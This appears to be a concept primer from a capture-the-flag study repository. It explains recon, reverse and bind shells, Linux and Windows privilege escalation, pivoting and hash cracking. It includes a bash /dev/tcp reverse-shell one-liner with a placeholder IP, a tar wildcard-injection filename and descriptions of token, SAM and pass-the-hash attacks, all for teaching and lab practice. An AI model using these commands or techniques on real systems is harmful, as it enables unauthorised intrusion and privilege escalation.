# Machines — concepts first (read this once, before the command sheets)

Goal: know *why* each step works, so that when a command fails you can reason about what is different on this box.

## 1. What a "machine" challenge is

You get an IP. Somewhere on it is a low-privilege flag (`user.txt`) and an administrator flag (`root.txt`). The path is almost always:

```
find services ──▶ find one weakness ──▶ run commands as a low user ("foothold") ──▶ find a second weakness ──▶ root / SYSTEM
   (recon)          (exploit / creds)           (shell)                               (privilege escalation)
```

Coming from web: the foothold is very often a web bug you already know (upload, LFI, SQLi, SSTI, command injection).
What is new is everything **around** it: other network services, getting an interactive shell, and the operating system's permission model.

## 2. Network basics you need

| Idea | Plain meaning |
|---|---|
| **Port** | a numbered door on the machine (1–65535). A **service** (program) listens behind it. TCP = connection-based (most things); UDP = connectionless (DNS, SNMP, TFTP) and slow to scan |
| **Open / closed / filtered** | a program answered / nothing listens / a firewall dropped the packet |
| **Scan** | knock on every door. `-p-` all TCP ports · `-sV` ask each service its version · `-sC` run default safe scripts · `-Pn` skip the ping check · `-sU` UDP |
| **Banner / version** | what the service says about itself. Exact version → search for a known exploit (CVE) |
| **`127.0.0.1` (localhost)** | a service bound here is reachable only *from the machine itself*. Invisible in your scan, visible once you have a shell → often the privesc path |
| **Virtual host** | one IP, several websites chosen by the `Host:` header. You must put the name in `/etc/hosts` because no real DNS knows it |
| **VPN interface (`tun0`)** | your address inside the lab network. Reverse shells must call *this* IP, not your home IP |
| **Subnet / pivot** | a second network only the compromised machine can reach; you route your traffic through it |

## 3. Shells

A **shell** = a program on the target that reads your commands and sends back output.

| Kind | Who connects to whom | When |
|---|---|---|
| **Reverse shell** | target → you (you listen with `nc -lvnp`) | default: outbound connections usually pass the firewall |
| **Bind shell** | you → target (target listens) | when the target cannot reach you |
| **Web shell** | you send HTTP requests to a script you uploaded (`?c=id`) | first step after an upload/write bug; then upgrade to a reverse shell |

- `bash -i >& /dev/tcp/IP/PORT 0>&1` means: start an interactive bash, connect its output **and** input to a TCP socket to you.
- A raw reverse shell is **not a terminal**: no arrow keys, `Ctrl+C` kills it, `su`/`sudo`/`ssh` refuse to ask for a password.
  The **TTY upgrade** (`python3 -c 'import pty…'` + `stty raw -echo`) creates a pseudo-terminal on the target and tells your own
  terminal to pass every key through unchanged.
- **Staged vs stageless** payloads (msfvenom): stageless (`shell_reverse_tcp`) is the whole shell, works with `nc`.
  Staged (`shell/reverse_tcp`) is a small loader that downloads the rest and needs Metasploit's handler.
- **File transfer** exists because the target has no tools: you serve files from your machine (`python3 -m http.server`) and the target fetches them.

## 4. Linux permission model → why each privesc works

- Every process runs as a **user id** (uid). `root` = uid 0 = no restrictions. Files have an owner, a group and `rwx` bits for owner/group/others.
- The whole of Linux privilege escalation is one sentence: **find something that runs as root and that you can influence** — its file, its input, its environment, or its bugs.

| Mechanism | What it is | Why it becomes root |
|---|---|---|
| **sudo** | config file saying "user X may run command Y as root" | if Y can run other commands or read/write files (editors, interpreters, `find`, `tar`…), so can you → GTFOBins |
| **SUID bit** (`-rwsr-xr-x`) | the program runs as its **owner** (root), whoever starts it | same idea; a custom SUID binary with a flaw, or a standard tool that should never be SUID |
| **Capabilities** | slices of root power given to one binary (`cap_setuid`, `cap_dac_read_search`…) | the slice is enough: `cap_setuid` on python = `os.setuid(0)` |
| **cron / timers** | commands root runs on a schedule | you can edit the script, a file it reads, or a directory in its path |
| **`PATH`** | list of folders searched for a command name | a root script calling `tar` instead of `/bin/tar` runs *your* `tar` if your folder comes first |
| **Wildcards** (`tar czf x *`) | the shell expands `*` to file names | a file named `--checkpoint-action=exec=sh x` becomes an option |
| **Groups** (`docker`, `lxd`, `disk`) | membership grants access to a powerful tool | docker can mount the host's `/` inside a container where you are root |
| **Writable `/etc/passwd`, service files, libraries** | system reads them as root | you write your own root user / command / code |
| **Kernel exploit** | a bug in the OS core | direct root; last resort, can crash the box |
| **Credentials** | passwords in configs, history, backups, databases | people reuse them for `root` or for a user who has sudo |

Read `sudo -l` output like this: `(root) NOPASSWD: /usr/bin/vim` = "as root, without password, this exact program".

## 5. Windows permission model → why each privesc works

| Idea | Plain meaning |
|---|---|
| **Accounts** | normal users, `Administrator`s, and service identities. **`NT AUTHORITY\SYSTEM`** is above Administrator — the OS itself |
| **Access token** | the badge attached to each process: user, groups, **privileges**, integrity level. Windows checks the token, not the name |
| **Privileges** (`whoami /priv`) | special powers on the token, independent of file permissions: `SeImpersonate`, `SeBackup`, `SeDebug`… |
| **UAC / integrity level** | an admin's normal processes run with a *filtered* (medium) token; "Run as administrator" gives the full (high) one. A UAC bypass gets the full token without the prompt |
| **Service** | background program, usually running as SYSTEM, defined by a registry entry with the path of its executable |
| **Registry** | the configuration database (`HKLM` = machine, `HKCU` = current user) |
| **ACLs** (`icacls`) | who may read/write/modify a file, folder, service or registry key |

Same sentence as Linux: **find something that runs as SYSTEM/admin and that you can influence.**

| Mechanism | Why it becomes SYSTEM |
|---|---|
| **Service with weak permissions** (you may change its config, replace its exe, or its path is unquoted with spaces) | Windows starts *your* program as the service's account |
| **`SeImpersonatePrivilege`** ("potato" attacks) | service accounts (IIS, MSSQL) are allowed to *act as any user who authenticates to them*. The tools trick a SYSTEM process into authenticating to you locally, then copy its token |
| **`SeBackupPrivilege`** | "may read any file for backup" → read the SAM/SYSTEM hives → password hashes |
| **AlwaysInstallElevated** | policy: any `.msi` installs as SYSTEM → install your own |
| **DLL hijacking** | a privileged program loads a library by name from a folder you can write |
| **Scheduled tasks / autoruns** | like cron: a privileged job runs a file you can modify |
| **Stored credentials** (registry, unattend files, PowerShell history, `cmdkey`) | log in as the admin directly |
| **Kernel / OS exploit** | old or unpatched build |

Hashes on Windows: local passwords are stored as **NT hashes** in the SAM; a hash can be used to log in without cracking
("pass-the-hash"). Domain-joined machines add a whole layer → [AD concepts](../../AD/01-cheatsheets/00-concepts.md).

## 6. Pivoting in one picture

```
you (10.10.14.2) ──VPN──▶ box A (10.10.10.5 / 172.16.1.5) ──▶ box B (172.16.1.10)   ← not reachable from you
```

| Term | Meaning |
|---|---|
| **Local forward** | "my port 8080 = B's port 80, through A" — to *reach* one internal service |
| **Remote (reverse) forward** | "A's port 9001 = my port 9001" — so B can *call back* to you (reverse shells) |
| **Dynamic / SOCKS proxy** | one local port that forwards to *any* host:port through A; tools use it via `proxychains` |
| **Tunnel tools** (chisel, ligolo-ng) | do the above without SSH; the agent on A connects **out** to you, which firewalls allow |

Through a SOCKS proxy only full TCP connections work: no ping, no SYN scan, no UDP → `nmap -sT -Pn`.

## 7. Passwords and hashes

- **Encoding** (base64, hex) is reversible by anyone · **encryption** is reversible with a key · a **hash** is one-way.
- "Cracking" = hashing guesses until one matches. Guesses come from a **wordlist** (rockyou), mutated by **rules** (`Password` → `P@ssword1!`), or from a **mask** (all 6-digit numbers).
- A **salt** makes each hash unique so one guess cannot be tested against all users at once. **Slow hashes** (bcrypt, sha512crypt) make each guess expensive → use a short, smart list.
- **Online** guessing (hydra against SSH/login form) is thousands of times slower than **offline** cracking and can lock accounts: small lists only.
- The single most common "trick" on boxes: a password found in one place works somewhere else.

## 8. Exploits and CVEs

- **CVE** = public id of a known bug. **PoC / exploit** = code that uses it. `searchsploit` / Exploit-DB / GitHub index them by product and version.
- **Metasploit** = a framework of ready exploits (`use`, `set RHOSTS`, `set LHOST tun0`, `run`) plus the handler that catches staged shells.
- An exploit is just a script that sends specific requests: open it, find the URL/path/port/credentials it assumes, adapt them.
- "Authenticated RCE" needs a login first → look for default or leaked credentials. "Unauthenticated" does not.

## 9. Glossary

**Foothold** first command execution · **privesc** privilege escalation · **lateral movement** moving to another user/host at the same level ·
**enumeration** listing everything before attacking · **RCE** remote code execution · **LFI** reading/including local files via a web bug ·
**LPE** local privilege escalation · **GTFOBins / LOLBAS** catalogues of legitimate binaries that can be abused (Linux / Windows) ·
**SUID** run-as-owner bit · **TTY/PTY** terminal device · **C2** command-and-control framework · **loot** credentials and files worth keeping ·
**SYSTEM** highest local Windows account · **UAC** admin-token filtering · **vhost** name-based website · **SOCKS** generic TCP proxy protocol.

## 10. Resources — ordered

**Read first (understanding)**

| Resource | Why |
|---|---|
| g0tmi1k, *Basic Linux Privilege Escalation* — <https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/> | the classic checklist that teaches what to look at and why |
| FuzzySecurity, *Windows Privilege Escalation Fundamentals* — <https://www.fuzzysecurity.com/tutorials/16.html> | same for Windows |
| HackTricks — <https://book.hacktricks.wiki/> (pages *Linux Privilege Escalation*, *Windows Local Privilege Escalation*, *Pentesting Network Services*) | one page per port and per technique, with explanations |
| itm4n blog — <https://itm4n.github.io/> | how the potato / token attacks really work |
| nmap book — <https://nmap.org/book/man.html> | what each scan flag does |
| OverTheWire *Bandit* — <https://overthewire.org/wargames/bandit/> | Linux command-line basics as a game |

**Open while working (reference)**

| Resource | Why |
|---|---|
| GTFOBins — <https://gtfobins.github.io/> | any Linux binary + sudo/SUID/capability → the exact command |
| LOLBAS — <https://lolbas-project.github.io/> | same for Windows built-ins (download, execute, bypass) |
| revshells — <https://www.revshells.com/> | reverse shell generator for every language, with encodings |
| Exploit-DB — <https://www.exploit-db.com/> | search product + version |
| PEASS-ng — <https://github.com/peass-ng/PEASS-ng> | linPEAS / winPEAS enumeration scripts |
| pspy — <https://github.com/DominicBreuker/pspy> | watch processes and cron jobs without root |
| InternalAllTheThings — <https://swisskyrepo.github.io/InternalAllTheThings/> | privesc, pivoting and persistence lists (moved out of PayloadsAllTheThings) |
| hashcat example hashes — <https://hashcat.net/wiki/doku.php?id=example_hashes> | recognise a hash format and its mode number |
| ligolo-ng docs — <https://docs.ligolo.ng/> · chisel — <https://github.com/jpillora/chisel> | pivoting tools |
| explainshell — <https://explainshell.com/> | paste a command, get each flag explained |

**Practice / watch**

| Resource | Why |
|---|---|
| 0xdf write-ups — <https://0xdf.gitlab.io/> | every retired HTB box, explained with the reasoning; searchable by tag |
| IppSec search — <https://ippsec.rocks/> | type a technique or service, jump to the video minute |
| HTB *Starting Point*, TryHackMe *Jr Penetration Tester* path | guided first boxes |

Local copies with more depth: [Linux privesc](../02-reference/codex-skills/linux-privilege-escalation/SKILL.md) ·
[Windows privesc](../02-reference/codex-skills/windows-privilege-escalation/SKILL.md) ·
[token impersonation](../02-reference/codex-skills/windows-token-impersonation/SKILL.md).
